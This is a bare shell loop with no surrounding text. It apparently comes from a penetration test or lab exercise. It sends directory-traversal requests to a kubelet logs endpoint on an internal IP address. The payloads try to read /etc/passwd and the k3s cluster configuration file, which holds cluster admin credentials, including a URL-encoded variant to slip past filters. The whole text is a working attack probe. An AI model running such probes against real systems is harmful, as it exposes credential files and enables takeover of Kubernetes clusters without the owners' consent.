for p in ../etc/passwd ../../etc/passwd ../etc/rancher/k3s/k3s.yaml ../../etc/rancher/k3s/k3s.yaml %2e%2e/etc/passwd; do
  echo "== $p"
  curl -sk -m 8 "https://10.10.3.11:10250/logs/$p" | head -c 300
  echo
done
